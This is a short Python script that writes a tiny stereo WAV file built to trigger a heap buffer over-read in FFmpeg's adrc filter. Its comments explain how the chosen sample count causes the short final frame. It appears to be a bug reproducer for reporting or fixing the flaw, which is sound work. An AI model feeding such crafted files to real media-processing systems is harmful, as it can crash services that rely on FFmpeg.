#!/usr/bin/env python3
"""Generate the minimal WAV that triggers the FFmpeg adrc heap-buffer-overflow."""
import struct
import wave

# 44.1 kHz, stereo, 132 samples per channel.
# At 44.1 kHz, adrc sets fft_size=256 and overlap=64.
# 132 samples is not a multiple of 64; the EOF short frame triggers the over-read.
SAMPLE_RATE = 44100
CHANNELS = 2
SAMPLES = 132

with wave.open("minimal.wav", "wb") as w:
    w.setnchannels(CHANNELS)
    w.setsampwidth(2)
    w.setframerate(SAMPLE_RATE)
    w.writeframes(b"".join(struct.pack("<h", 1000) for _ in range(SAMPLES * CHANNELS)))

print("wrote minimal.wav")
